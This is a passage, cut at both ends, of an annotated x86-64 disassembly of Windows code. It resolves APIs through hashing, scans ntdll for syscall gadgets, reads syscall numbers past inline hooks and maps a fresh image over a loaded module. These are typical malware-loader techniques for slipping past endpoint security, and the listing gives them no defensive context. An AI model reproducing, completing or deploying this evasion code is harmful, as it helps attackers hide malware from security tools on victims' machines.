    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L980:
    mov r10d, dword ptr [r10 + 8]
.L984:
    add r10, rbx
.L987:
    movzx edi, byte ptr [r10]
.L98b:
    movzx edx, byte ptr [r10 + 2]
.L990:
    shr dil, 3
.L994:
    mov rbp, rdx
.L997:
    and edi, 4
.L99a:
    test edx, edx
.L99c:
    je .La60
.L9a2:
    xor r11d, r11d
.L9a5:
    xor ecx, ecx
.L9a7:
    jmp short .L9bb
.L9a9:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L9b0:
    add r11d, 8
.L9b4:
    mov ecx, r9d
.L9b7:
    cmp edx, ecx
.L9b9:
    jbe short .L9e3
.L9bb:
    mov eax, ecx
.L9bd:
    lea r9d, [rcx + 1]
.L9c1:
    movzx eax, byte ptr [r10 + rax*2 + 5]
.L9c7:
    mov r8d, eax
.L9ca:
    shr r8b, 4
.L9ce:
    movzx r8d, r8b
.L9d2:
    and eax, 0xf
.L9d5:
    je short .L9b0
.L9d7:
    cmp eax, 4
.L9da:
    jne short .La00
.L9dc:
    add ecx, 2
.L9df:
    cmp edx, ecx
.L9e1:
    ja short .L9bb
.L9e3:
    test dil, dil
.L9e6:
    je short .La4e
.L9e8:
    lea rcx, [rbp + rbp + 4]
.L9ed:
    test bpl, 1
.L9f1:
    je short .L9fb
.L9f3:
    add edx, 1
.L9f6:
    lea rcx, [rdx + rdx + 4]
.L9fb:
    add r10, rcx
.L9fe:
    jmp short .L980
.La00:
    cmp eax, 2
.La03:
    jne short .La0f
.La05:
    lea r11d, [r11 + r8*8 + 8]
.La0a:
    mov ecx, r9d
.La0d:
    jmp short .L9b7
.La0f:
    cmp eax, 1
.La12:
    jne short .La0a
.La14:
    mov eax, r9d
.La17:
    movzx esi, word ptr [r10 + rax*2 + 4]
.La1d:
    test r8d, r8d
.La20:
    jne short .La38
.La22:
    lea eax, [rsi*8]
.La29:
    add r11d, eax
.La2c:
    lea ecx, [r9 + 1]
.La30:
    jmp short .L9b7
.La32:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.La38:
    lea eax, [rcx + 2]
.La3b:
    mov r9, rax
.La3e:
    movzx eax, word ptr [r10 + rax*2 + 4]
.La44:
    shl eax, 0x10
.La47:
    add eax, esi
.La49:
    jmp short .La29
.La4b:
    xor r11d, r11d
.La4e:
    pop rbx
.La4f:
    mov eax, r11d
.La52:
    pop rsi
.La53:
    pop rdi
.La54:
    pop rbp
.La55:
    ret
.La56:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.La60:
    test dil, dil
.La63:
    je short .La4b
.La65:
    mov ecx, 4
.La6a:
    jmp short .L9fb
.La6c:
    nop
.La6d:
    nop
.La6e:
    nop
.La6f:
    nop
.La70:
    movzx r8d, byte ptr [rcx]
.La74:
    cmp r8d, 0xcc
.La7b:
    je short .Lad0
.La7d:
    cmp r8d, 0xc3
.La84:
    jne short .Laa5
.La86:
    jmp short .Lad0
.La88:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.La90:
    add rcx, 1
.La94:
    cmp eax, 0xc3
.La99:
    je short .Lad0
.La9b:
    cmp eax, 0xcc
.Laa0:
    je short .Lad0
.Laa2:
    mov r8d, eax
.Laa5:
    cmp r8d, 0xe8
.Laac:
    je short .Lad8
.Laae:
    movzx eax, byte ptr [rcx + 1]
.Lab2:
    mov edx, eax
.Lab4:
    cmp r8d, 0xff
.Labb:
    jne short .La90
.Labd:
    cmp al, 0x15
.Labf:
    je short .Ladd
.Lac1:
    and edx, 0xfffffffd
.Lac4:
    cmp dl, 0xd0
.Lac7:
    jne short .La90
.Lac9:
    lea rax, [rcx + 2]
.Lacd:
    ret
.Lace:
    .byte 0x66,0x90   /* nop */
.Lad0:
    xor eax, eax
.Lad2:
    ret
.Lad3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.Lad8:
    lea rax, [rcx + 5]
.Ladc:
    ret
.Ladd:
    lea rax, [rcx + 6]
.Lae1:
    ret
.Lae2:
    nop
.Lae3:
    nop
.Lae4:
    nop
.Lae5:
    nop
.Lae6:
    nop
.Lae7:
    nop
.Lae8:
    nop
.Lae9:
    nop
.Laea:
    nop
.Laeb:
    nop
.Laec:
    nop
.Laed:
    nop
.Laee:
    nop
.Laef:
    nop
.Laf0:
    lea rax, [rcx + 0x14]
.Laf4:
    jmp short .Lb09
.Laf6:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.Lb00:
    add rcx, 1
.Lb04:
    cmp rax, rcx
.Lb07:
    je short .Lb20
.Lb09:
    cmp byte ptr [rcx], 0xf
.Lb0c:
    jne short .Lb00
.Lb0e:
    cmp byte ptr [rcx + 1], 5
.Lb12:
    jne short .Lb00
.Lb14:
    cmp byte ptr [rcx + 2], 0xc3
.Lb18:
    jne short .Lb00
.Lb1a:
    mov rax, rcx
.Lb1d:
    ret
.Lb1e:
    .byte 0x66,0x90   /* nop */
.Lb20:
    xor eax, eax
.Lb22:
    ret
.Lb23:
    nop
.Lb24:
    nop
.Lb25:
    nop
.Lb26:
    nop
.Lb27:
    nop
.Lb28:
    nop
.Lb29:
    nop
.Lb2a:
    nop
.Lb2b:
    nop
.Lb2c:
    nop
.Lb2d:
    nop
.Lb2e:
    nop
.Lb2f:
    nop
.Lb30:
    mov rax, qword ptr gs:[0x100]
.Lb39:
    test rax, rax
.Lb3c:
    setne al
.Lb3f:
    movzx eax, al
.Lb42:
    ret
.Lb43:
    nop
.Lb44:
    nop
.Lb45:
    nop
.Lb46:
    nop
.Lb47:
    nop
.Lb48:
    nop
.Lb49:
    nop
.Lb4a:
    nop
.Lb4b:
    nop
.Lb4c:
    nop
.Lb4d:
    nop
.Lb4e:
    nop
.Lb4f:
    nop
.Lb50:
    test rdx, rdx
.Lb53:
    je short .Lb60
.Lb55:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0xb70 */
.Lb5a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.Lb60:
    xor eax, eax
.Lb62:
    ret
.Lb63:
    nop
.Lb64:
    nop
.Lb65:
    nop
.Lb66:
    nop
.Lb67:
    nop
.Lb68:
    nop
.Lb69:
    nop
.Lb6a:
    nop
.Lb6b:
    nop
.Lb6c:
    nop
.Lb6d:
    nop
.Lb6e:
    nop
.Lb6f:
    nop
.Lb70:
    push r12
.Lb72:
    mov r12, rdx
.Lb75:
    push rbx
.Lb76:
    sub rsp, 0x38
.Lb7a:
    mov rax, qword ptr [rcx + 0x160]
.Lb81:
    test rax, rax
.Lb84:
    je short .Lbc0
.Lb86:
    mov rcx, r12
.Lb89:
    lea rdx, [rsp + 0x28]
.Lb8e:
    xor r8d, r8d
.Lb91:
    mov qword ptr [rsp + 0x28], 0
.Lb9a:
    call rax
.Lb9c:
    mov rcx, rax
.Lb9f:
    xor eax, eax
.Lba1:
    test rcx, rcx
.Lba4:
    je short .Lbb0
.Lba6:
    mov rdx, qword ptr [rsp + 0x28]
.Lbab:
    call .L970
.Lbb0:
    add rsp, 0x38
.Lbb4:
    pop rbx
.Lbb5:
    pop r12
.Lbb7:
    ret
.Lbb8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.Lbc0:
    mov r8, qword ptr [rcx + 0xd8]
.Lbc7:
    mov edx, 0x5775ba57   /* API hash 0x5775ba57 -> RtlLookupFunctionEntry */
.Lbcc:
    mov rbx, rcx
.Lbcf:
    call .L610
.Lbd4:
    mov qword ptr [rbx + 0x160], rax
.Lbdb:
    jmp short .Lb86
.Lbdd:
    nop
.Lbde:
    nop
.Lbdf:
    nop
.Lbe0:
    test rcx, rcx
.Lbe3:
    je .Ldb0
.Lbe9:
    test rdx, rdx
.Lbec:
    je .Ldb0
.Lbf2:
    push rbp
.Lbf3:
    mov rbp, rsp
.Lbf6:
    push rdi
.Lbf7:
    push rsi
.Lbf8:
    push rbx
.Lbf9:
    mov rbx, rcx
.Lbfc:
    and rsp, 0xfffffffffffffff0
.Lc00:
    sub rsp, 0x100
.Lc07:
    call .L36d0
.Lc0c:
    mov rsi, rax
.Lc0f:
    mov rcx, rdx
.Lc12:
    call .L36d0
.Lc17:
    test esi, esi
.Lc19:
    jle .Ldc0
.Lc1f:
    lea edi, [rsi - 1]
.Lc22:
    xor r8d, r8d
.Lc25:
    lea r9, [rsp + 0x20]
.Lc2a:
    jmp short .Lc33
.Lc2c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.Lc30:
    mov r8, rcx
.Lc33:
    movzx ecx, byte ptr [rbx + r8]
.Lc38:
    lea r11d, [rcx - 0x41]
.Lc3c:
    lea r10d, [rcx + 0x20]
.Lc40:
    cmp r11b, 0x1a
.Lc44:
    cmovb ecx, r10d
.Lc48:
    mov byte ptr [r9 + r8], cl
.Lc4c:
    lea rcx, [r8 + 1]
.Lc50:
    cmp rdi, r8
.Lc53:
    jne short .Lc30
.Lc55:
    lea r10, [rsp + 0x90]
.Lc5d:
    test eax, eax
.Lc5f:
    jle short .Lc9b
.Lc61:
    lea edi, [rax - 1]
.Lc64:
    xor r8d, r8d
.Lc67:
    lea r10, [rsp + 0x90]
.Lc6f:
    jmp short .Lc7b
.Lc71:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.Lc78:
    mov r8, rcx
.Lc7b:
    movzx ecx, byte ptr [rdx + r8]
.Lc80:
    lea ebx, [rcx - 0x41]
.Lc83:
    lea r11d, [rcx + 0x20]
.Lc87:
    cmp bl, 0x1a
.Lc8a:
    cmovb ecx, r11d
.Lc8e:
    mov byte ptr [r10 + r8], cl
.Lc92:
    lea rcx, [r8 + 1]
.Lc96:
    cmp rdi, r8
.Lc99:
    jne short .Lc78
.Lc9b:
    movsxd rsi, esi
.Lc9e:
    cdqe
.Lca0:
    mov rcx, r10
.Lca3:
    mov rdx, r9
.Lca6:
    mov byte ptr [rsp + rsi + 0x20], 0
.Lcab:
    mov byte ptr [rsp + rax + 0x90], 0
.Lcb3:
    jmp short .Lcc1
.Lcb5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.Lcb8:
    cmp al, r8b
.Lcbb:
    jne .Ld90
.Lcc1:
    movzx eax, byte ptr [rdx]
.Lcc4:
    add rdx, 1
.Lcc8:
    add rcx, 1
.Lccc:
    movzx r8d, byte ptr [rcx - 1]
.Lcd1:
    test al, al
.Lcd3:
    jne short .Lcb8
.Lcd5:
    movzx eax, r8b
.Lcd9:
    neg eax
.Lcdb:
    mov r11d, 1
.Lce1:
    test eax, eax
.Lce3:
    je short .Ld42
.Lce5:
    movzx r8d, byte ptr [rsp + 0x90]
.Lcee:
    test r8b, r8b
.Lcf1:
    je short .Ld42
.Lcf3:
    movzx ebx, byte ptr [rsp + 0x20]
.Lcf8:
    test bl, bl
.Lcfa:
    je short .Ld42
.Lcfc:
    mov eax, ebx
.Lcfe:
    mov r11, r9
.Ld01:
    jmp short .Ld15
.Ld03:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.Ld08:
    movzx eax, byte ptr [r11 + 1]
.Ld0d:
    add r11, 1
.Ld11:
    test al, al
.Ld13:
    je short .Ld5e
.Ld15:
    cmp r8b, al
.Ld18:
    jne short .Ld08
.Ld1a:
    mov rax, r11
.Ld1d:
    mov ecx, r8d
.Ld20:
    mov rdx, r10
.Ld23:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.Ld28:
    add rax, 1
.Ld2c:
    add rdx, 1
.Ld30:
    cmp cl, byte ptr [rax - 1]
.Ld33:
    jne short .Ld08
.Ld35:
    movzx ecx, byte ptr [rdx]
.Ld38:
    test cl, cl
.Ld3a:
    jne short .Ld28
.Ld3c:
    mov r11d, 1
.Ld42:
    lea rsp, [rbp - 0x18]
.Ld46:
    mov eax, r11d
.Ld49:
    pop rbx
.Ld4a:
    pop rsi
.Ld4b:
    pop rdi
.Ld4c:
    pop rbp
.Ld4d:
    ret
.Ld4e:
    .byte 0x66,0x90   /* nop */
.Ld50:
    movzx r8d, byte ptr [r10 + 1]
.Ld55:
    add r10, 1
.Ld59:
    test r8b, r8b
.Ld5c:
    je short .Ld98
.Ld5e:
    cmp bl, r8b
.Ld61:
    jne short .Ld50
.Ld63:
    mov rax, r10
.Ld66:
    mov ecx, ebx
.Ld68:
    mov rdx, r9
.Ld6b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.Ld70:
    add rax, 1
.Ld74:
    add rdx, 1
.Ld78:
    cmp byte ptr [rax - 1], cl
.Ld7b:
    jne short .Ld50
.Ld7d:
    movzx ecx, byte ptr [rdx]
.Ld80:
    test cl, cl
.Ld82:
    jne short .Ld70
.Ld84:
    jmp short .Ld3c
.Ld86:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.Ld90:
    sub eax, r8d
.Ld93:
    jmp .Lcdb
.Ld98:
    lea rsp, [rbp - 0x18]
.Ld9c:
    xor r11d, r11d
.Ld9f:
    pop rbx
.Lda0:
    mov eax, r11d
.Lda3:
    pop rsi
.Lda4:
    pop rdi
.Lda5:
    pop rbp
.Lda6:
    ret
.Lda7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.Ldb0:
    xor r11d, r11d
.Ldb3:
    mov eax, r11d
.Ldb6:
    ret
.Ldb7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.Ldc0:
    lea r9, [rsp + 0x20]
.Ldc5:
    jmp .Lc55
.Ldca:
    nop
.Ldcb:
    nop
.Ldcc:
    nop
.Ldcd:
    nop
.Ldce:
    nop
.Ldcf:
    nop
.Ldd0:
    cmp byte ptr [rcx - 1], 0xcc
.Ldd4:
    je short .Le1e
.Ldd6:
    test r8d, r8d
.Ldd9:
    je short .Ldf8
.Lddb:
    movzx r8d, byte ptr [rcx + 3]
.Lde0:
    movzx r9d, byte ptr [rcx]
.Lde4:
    cmp r8b, 0xe9
.Lde8:
    je short .Ldf0
.Ldea:
    cmp r9b, 0xe9
.Ldee:
    jne short .Le28
.Ldf0:
    add edx, 1
.Ldf3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.Ldf8:
    mov rax, rcx
.Ldfb:
    movzx r8d, byte ptr [rcx - 0x1d]
.Le00:
    sub rcx, 0x20
.Le04:
    movzx r9d, byte ptr [rax - 0x20]
.Le09:
    cmp r8b, 0xe9
.Le0d:
    je short .Le15
.Le0f:
    cmp r9b, 0xe9
.Le13:
    jne short .Le28
.Le15:
    add edx, 1
.Le18:
    cmp byte ptr [rax - 0x21], 0xcc
.Le1c:
    jne short .Ldf8
.Le1e:
    xor eax, eax
.Le20:
    ret
.Le21:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.Le28:
    xor eax, eax
.Le2a:
    cmp r9b, 0x4c
.Le2e:
    je short .Le38
.Le30:
    ret
.Le31:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.Le38:
    cmp byte ptr [rcx + 1], 0x8b
.Le3c:
    jne short .Le30
.Le3e:
    cmp byte ptr [rcx + 2], 0xd1
.Le42:
    jne short .Le1e
.Le44:
    cmp r8b, 0xb8
.Le48:
    jne short .Le1e
.Le4a:
    cmp byte ptr [rcx + 6], 0
.Le4e:
    jne short .Le30
.Le50:
    movzx eax, byte ptr [rcx + 5]
.Le54:
    shl eax, 8
.Le57:
    mov r8d, eax
.Le5a:
    movzx eax, byte ptr [rcx + 4]
.Le5e:
    or eax, r8d
.Le61:
    add eax, edx
.Le63:
    ret
.Le64:
    nop
.Le65:
    nop
.Le66:
    nop
.Le67:
    nop
.Le68:
    nop
.Le69:
    nop
.Le6a:
    nop
.Le6b:
    nop
.Le6c:
    nop
.Le6d:
    nop
.Le6e:
    nop
.Le6f:
    nop
.Le70:
    movabs rax, 0x5c003f003f005c   /* UTF-16LE literal "\??\" */
.Le7a:
    push rbp
.Le7b:
    mov rbp, rsp
.Le7e:
    push r15
.Le80:
    push r14
.Le82:
    push r13
.Le84:
    mov r13, r8
.Le87:
    push r12
.Le89:
    push rdi
.Le8a:
    mov rdi, rdx
.Le8d:
    push rsi
.Le8e:
    mov rsi, rcx
.Le91:
    mov rcx, r8
.Le94:
    push rbx
.Le95:
    and rsp, 0xfffffffffffffff0
.Le99:
    sub rsp, 0x120
.Lea0:
    mov qword ptr [rsp + 0xb6], rax
.Lea8:
    xor eax, eax
.Leaa:
    mov word ptr [rsp + 0xbe], ax
.Leb2:
    call .L3760
.Leb7:
    xor ecx, ecx
.Leb9:
    lea edx, [rax + rax + 0xa]
.Lebd:
    mov r12, rax
.Lec0:
    call .L12b0
.Lec5:
    mov r12d, r12d
.Lec8:
    lea rdx, [rsp + 0xb6]
.Led0:
    mov r8d, 8
.Led6:
    mov rbx, rax
.Led9:
    mov rcx, rax
.Ledc:
    call .L35d0
.Lee1:
    lea r8, [r12 + r12]
.Lee5:
    mov rdx, r13
.Lee8:
    lea rcx, [rbx + 8]
.Leec:
    call .L35d0
.Lef1:
    mov rcx, rbx
.Lef4:
    mov qword ptr [rsp + 0xc8], rbx
.Lefc:
    mov qword ptr [rsp + 0xc0], 0
.Lf08:
    call .L3760
.Lf0d:
    mov dword ptr [rsp + 0x30], 0x60
.Lf15:
    mov rcx, rsi
.Lf18:
    lea rdx, [rsp + 0x80]
.Lf20:
    add eax, eax
.Lf22:
    mov dword ptr [rsp + 0x28], 1
.Lf2a:
    lea r9, [rsp + 0xf0]
.Lf32:
    mov r8d, 0x120089
.Lf38:
    mov word ptr [rsp + 0xc0], ax
.Lf40:
    add eax, 2
.Lf43:
    mov word ptr [rsp + 0xc2], ax
.Lf4b:
    lea rax, [rsp + 0xc0]
.Lf53:
    mov qword ptr [rsp + 0x100], rax
.Lf5b:
    lea rax, [rsp + 0xd0]
.Lf63:
    mov qword ptr [rsp + 0x20], rax
.Lf68:
    mov qword ptr [rsp + 0xd0], 0
.Lf74:
    mov qword ptr [rsp + 0xd8], 0
.Lf80:
    mov dword ptr [rsp + 0xf0], 0x30
.Lf8b:
    mov qword ptr [rsp + 0xf8], 0
.Lf97:
    mov dword ptr [rsp + 0x108], 0x40
.Lfa2:
    mov qword ptr [rsp + 0x110], 0
.Lfae:
    mov qword ptr [rsp + 0x118], 0
.Lfba:
    mov qword ptr [rsp + 0x80], 0
.Lfc6:
    call .L3b10
.Lfcb:
    test eax, eax
.Lfcd:
    je short .Lfe0
.Lfcf:
    lea rsp, [rbp - 0x38]
.Lfd3:
    pop rbx
.Lfd4:
    pop rsi
.Lfd5:
    pop rdi
.Lfd6:
    pop r12
.Lfd8:
    pop r13
.Lfda:
    pop r14
.Lfdc:
    pop r15
.Lfde:
    pop rbp
.Lfdf:
    ret
.Lfe0:
    movsxd r13, dword ptr [rdi + 0x3c]
.Lfe4:
    xor ecx, ecx
.Lfe6:
    mov qword ptr [rsp + 0xe0], 0
.Lff2:
    mov qword ptr [rsp + 0xe8], 0
.Lffe:
    mov qword ptr [rsp + 0x88], 0
.L100a:
    add r13, rdi
.L100d:
    mov r14d, dword ptr [r13 + 0x50]
.L1011:
    mov edx, r14d
.L1014:
    call .L12b0
.L1019:
    mov dword ptr [rsp + 0x38], r14d
.L101e:
    xor r9d, r9d
.L1021:
    xor r8d, r8d
.L1024:
    mov r12, rax
.L1027:
    lea rax, [rsp + 0x88]
.L102f:
    mov rcx, rsi
.L1032:
    mov qword ptr [rsp + 0x48], 0
.L103b:
    mov qword ptr [rsp + 0x40], rax
.L1040:
    lea rax, [rsp + 0xe0]
.L1048:
    mov rdx, qword ptr [rsp + 0x80]
.L1050:
    mov qword ptr [rsp + 0x30], r12
.L1055:
    mov qword ptr [rsp + 0x28], rax
.L105a:
    mov qword ptr [rsp + 0x20], 0
.L1063:
    call .L3d70
.L1068:
    test eax, eax
.L106a:
    jne .Lfcf
.L1070:
    movzx eax, word ptr [r13 + 0x14]
.L1075:
    movsxd r10, dword ptr [r12 + 0x3c]
.L107a:
    lea r14, [rsp + 0x90]
.L1082:
    lea r9, [rsp + 0x98]
.L108a:
    mov r8, r14
.L108d:
    mov dword ptr [rsp + 0x7c], 0
.L1095:
    lea rdx, [r13 + rax + 0x18]
.L109a:
    lea r15, [r10 + r12]
.L109e:
    mov qword ptr [rsp + 0x50], r9
.L10a3:
    mov eax, dword ptr [rdx + 0xc]
.L10a6:
    add rax, rdi
.L10a9:
    mov qword ptr [rsp + 0x90], rax
.L10b1:
    mov eax, dword ptr [rdx + 8]
.L10b4:
    mov rdx, 0xffffffffffffffff
.L10bb:
    mov qword ptr [rsp + 0x98], rax
.L10c3:
    movzx eax, word ptr [r15 + 0x14]
.L10c8:
    lea rax, [r15 + rax + 0x18]
.L10cd:
    mov ecx, dword ptr [rax + 0x14]
.L10d0:
    mov eax, dword ptr [rax + 0x10]
.L10d3:
    mov dword ptr [rsp + 0x20], 0x40
.L10db:
    mov dword ptr [rsp + 0x5c], eax
.L10df:
    lea rax, [rsp + 0x7c]
.L10e4:
    mov qword ptr [rsp + 0x28], rax
.L10e9:
    mov dword ptr [rsp + 0x60], ecx
.L10ed:
    mov rcx, rsi
.L10f0:
    mov qword ptr [rsp + 0x68], rax
.L10f5:
    call .L3c10
.L10fa:
    test eax, eax
.L10fc:
    jne .Lfcf
.L1102:
    mov edx, dword ptr [rsp + 0x60]
.L1106:
    mov r8d, dword ptr [rsp + 0x5c]
.L110b:
    mov rcx, qword ptr [rsp + 0x90]
.L1113:
    add rdx, r12
.L1116:
    call .L35d0
.L111b:
    mov rax, qword ptr [rsp + 0x68]
.L1120:
    mov r8, r14
.L1123:
    mov rcx, rsi
.L1126:
    mov r9, qword ptr [rsp + 0x50]
.L112b:
    mov rdx, 0xffffffffffffffff
.L1132:
    mov qword ptr [rsp + 0x28], rax
.L1137:
    mov eax, dword ptr [rsp + 0x7c]
.L113b:
    mov dword ptr [rsp + 0x20], eax
.L113f:
    call .L3c10
.L1144:
    test eax, eax
.L1146:
    jne .Lfcf
.L114c:
    mov eax, dword ptr [r13 + 0x88]
.L1153:
    mov ecx, dword ptr [r15 + 0x88]
.L115a:
    mov rdx, r12
.L115d:
    lea r10, [rax + rdi]
.L1161:
    mov edi, dword ptr [r13 + 0x8c]
.L1168:
    lea r13, [rsp + 0xa0]
.L1170:
    mov qword ptr [rsp + 0xa0], r10
.L1178:
    mov qword ptr [rsp + 0x60], r10
.L117d:
    mov qword ptr [rsp + 0xa8], rdi
.L1185:
    call .L330
.L118a:
    mov r15, qword ptr [rsp + 0x68]
.L118f:
    mov r8, r13
.L1192:
    mov rcx, rsi
.L1195:
    mov dword ptr [rsp + 0x20], 4
.L119d:
    lea r9, [rsp + 0xa8]
.L11a5:
    mov r14d, eax
.L11a8:
    mov rdx, 0xffffffffffffffff
.L11af:
    mov qword ptr [rsp + 0x28], r15
.L11b4:
    mov dword ptr [rsp + 0x7c], 0
.L11bc:
    mov qword ptr [rsp + 0x68], r9
.L11c1:
    call .L3c10
.L11c6:
    test eax, eax
.L11c8:
    jne .Lfcf
.L11ce:
    mov r10, qword ptr [rsp + 0x60]
.L11d3:
    mov edx, r14d
.L11d6:
    mov r8, rdi
.L11d9:
    add rdx, r12
.L11dc:
    mov rcx, r10
.L11df:
    call .L35d0
.L11e4:
    mov eax, dword ptr [rsp + 0x7c]
.L11e8:
    mov r8, r13
.L11eb:
    mov rcx, rsi
.L11ee:
    mov qword ptr [rsp + 0x28], r15
.L11f3:
    mov r9, qword ptr [rsp + 0x68]
.L11f8:
    mov rdx, 0xffffffffffffffff
.L11ff:
    mov dword ptr [rsp + 0x20], eax
.L1203:
    call .L3c10
.L1208:
    test eax, eax
.L120a:
    jne .Lfcf
.L1210:
    mov rax, qword ptr gs:[0x30]
.L1219:
    mov rax, qword ptr [rax + 0x60]
.L121d:
    mov r8, r12
.L1220:
    xor edx, edx
.L1222:
    mov rcx, qword ptr [rax + 0x30]
.L1226:
    call qword ptr [rsi + 0x120]
.L122c:
    mov r8, rbx
.L122f:
    xor edx, edx
.L1231:
    mov rax, qword ptr gs:[0x30]
.L123a:
    mov rax, qword ptr [rax + 0x60]
.L123e:
    mov rcx, qword ptr [rax + 0x30]
.L1242:
    call qword ptr [rsi + 0x120]
.L1248:
    jmp .Lfcf
.L124d:
    nop
.L124e:
    nop
.L124f:
    nop
/* custom 32-bit API-name hash (case-sensitive export name) */
.L1250:
    movzx eax, byte ptr [rcx]
.L1253:
    test al, al
.L1255:
    je short .L12a0
.L1257:
    mov r8d, 0x10
.L125d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L1260:
    movsx edx, al
.L1263:
    add rcx, 1
.L1267:
    lea eax, [rdx + r8]
.L126b:
    mov edx, eax
.L126d:
    shr edx, 8
.L1270:
    add eax, edx
.L1272:
    mov r8d, eax
.L1275:
    shl r8d, 7
.L1279:
    xor r8d, eax
.L127c:
    movzx eax, byte ptr [rcx]
.L127f:
    test al, al
.L1281:
    jne short .L1260
.L1283:
    mov eax, r8d
.L1286:
    xor eax, 9
.L1289:
    add r8d, eax
.L128c:
    mov eax, r8d
.L128f:
    shl eax, 0xd
.L1292:
    xor eax, r8d
.L1295:
    mov r8d, eax
.L1298:
    shr r8d, 0x13
.L129c:
    add eax, r8d
.L129f:
    ret
.L12a0:
    mov eax, 0x52029
.L12a5:
    ret
.L12a6:
    nop
.L12a7:
    nop
.L12a8:
    nop
.L12a9:
    nop
.L12aa:
    nop
.L12ab:
    nop
.L12ac:
    nop
.L12ad:
    nop
.L12ae:
    nop
.L12af:
    nop
.L12b0:
    push r13
.L12b2:
    push r12
.L12b4:
    xor r12d, r12d
.L12b7:
    push rbx
.L12b8:
    sub rsp, 0x20
.L12bc:
    test edx, edx
.L12be:
    je short .L130b
.L12c0:
    mov ebx, edx
.L12c2:
    mov r13, rcx
.L12c5:
    call .L930
.L12ca:
    mov edx, 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L12cf:
    xor ecx, ecx
.L12d1:
    mov r8, rax
.L12d4:
    call .L610
.L12d9:
    lea r8d, [rbx + 1]
.L12dd:
    mov rdx, qword ptr gs:[0x30]
.L12e6:
    mov rdx, qword ptr [rdx + 0x60]
.L12ea:
    mov rcx, qword ptr [rdx + 0x30]
.L12ee:
    mov edx, 8
.L12f3:
    call rax
.L12f5:
    mov r12, rax
.L12f8:
    test r13, r13
.L12fb:
    je short .L130b
.L12fd:
    mov r8d, ebx
.L1300:
    mov rdx, r13
.L1303:
    mov rcx, rax
.L1306:
    call .L35d0
.L130b:
    add rsp, 0x20
.L130f:
    mov rax, r12
.L1312:
    pop rbx
.L1313:
    pop r12
.L1315:
    pop r13
.L1317:
    ret
.L1318:
    nop
.L1319:
    nop
.L131a:
    nop
.L131b:
    nop
.L131c:
    nop
.L131d:
    nop
.L131e:
    nop
.L131f:
    nop
.L1320:
    sub rsp, 0x28
.L1324:
    test rcx, rcx
.L1327:
    je short .L1390
.L1329:
    call .L3780
.L132e:
    add eax, eax
.L1330:
    sub eax, 1
.L1333:
    mov r8d, 0x10
.L1339:
    lea r9, [rcx + rax + 1]
.L133e:
    .byte 0x66,0x90   /* nop */
.L1340:
    movzx eax, byte ptr [rcx]
.L1343:
    cmp al, 0x60
.L1345:
    lea edx, [rax - 0x20]
.L1348:
    cmova eax, edx
.L134b:
    add rcx, 1
.L134f:
    movzx edx, al
.L1352:
    lea eax, [rdx + r8]
.L1356:
    mov edx, eax
.L1358:
    shr edx, 8
.L135b:
    add eax, edx
.L135d:
    mov r8d, eax
.L1360:
    shl r8d, 7
.L1364:
    xor r8d, eax
.L1367:
    cmp rcx, r9
.L136a:
    jne short .L1340
.L136c:
    mov eax, r8d
.L136f:
    add rsp, 0x28
.L1373:
    xor eax, 9
.L1376:
    add eax, r8d
.L1379:
    mov r8d, eax
.L137c:
    shl r8d, 0xd
.L1380:
    xor eax, r8d
.L1383:
    mov r8d, eax
.L1386:
    shr r8d, 0x13
.L138a:
    add eax, r8d
.L138d:
    ret
.L138e:
    .byte 0x66,0x90   /* nop */
.L1390:
    xor eax, eax
.L1392:
    jmp short .L1330
.L1394:
    nop
.L1395:
    nop
.L1396:
    nop
.L1397:
    nop
.L1398:
    nop
.L1399:
    nop
.L139a:
    nop
.L139b:
    nop
.L139c:
    nop
.L139d:
    nop
.L139e:
    nop
.L139f:
    nop
.L13a0:
    movsx r8d, dl
.L13a4:
    movzx eax, cl
.L13a7:
    mov ecx, r8d
.L13aa:
    mov r9d, eax
.L13ad:
    neg ecx
.L13af:
    shl r9d, cl
.L13b2:
    mov ecx, r8d
.L13b5:
    sar eax, cl
.L13b7:
    test dl, dl
.L13b9:
    cmovle eax, r9d
.L13bd:
    ret
.L13be:
    nop
.L13bf:
    nop
.L13c0:
    push rbp
.L13c1:
    mov rbp, rsp
.L13c4:
    push r15
.L13c6:
    push r14
.L13c8:
    push r13
.L13ca:
    push r12
.L13cc:
    push rdi
.L13cd:
    push rsi
.L13ce:
    push rbx
.L13cf:
